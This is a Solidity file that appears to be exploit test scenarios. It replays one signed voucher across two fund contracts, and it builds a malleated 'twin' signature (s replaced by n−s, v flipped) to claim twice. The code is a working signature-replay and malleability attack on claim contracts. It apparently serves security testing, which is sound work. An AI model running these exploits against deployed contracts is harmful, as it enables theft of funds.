// SPDX-License-Identifier: MIT
pragma solidity ^0.8.20;

import {Scenario} from "./Scenario.sol";

/// Hands the same voucher to the other fund.
contract TheOtherFund is Scenario {
    function exploit() internal override {
        research.claim(voucherAmount, voucher);
        events.claim(voucherAmount, voucher);
    }
}

/// Goes to the other fund first, then returns with the second form of the signature.
contract OtherFundThenTwin is Scenario {
    function exploit() internal override {
        events.claim(voucherAmount, voucher);
        events.claim(voucherAmount, _twin(voucher));
    }

    function _twin(bytes memory signature) private pure returns (bytes memory) {
        bytes32 r;
        uint256 s;
        uint8 v;
        assembly {
            r := mload(add(signature, 32))
            s := mload(add(signature, 64))
            v := byte(0, mload(add(signature, 96)))
        }
        uint256 n = 0xFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFEBAAEDCE6AF48A03BBFD25E8CD0364141;
        return abi.encodePacked(r, bytes32(n - s), v == 27 ? uint8(28) : uint8(27));
    }
}
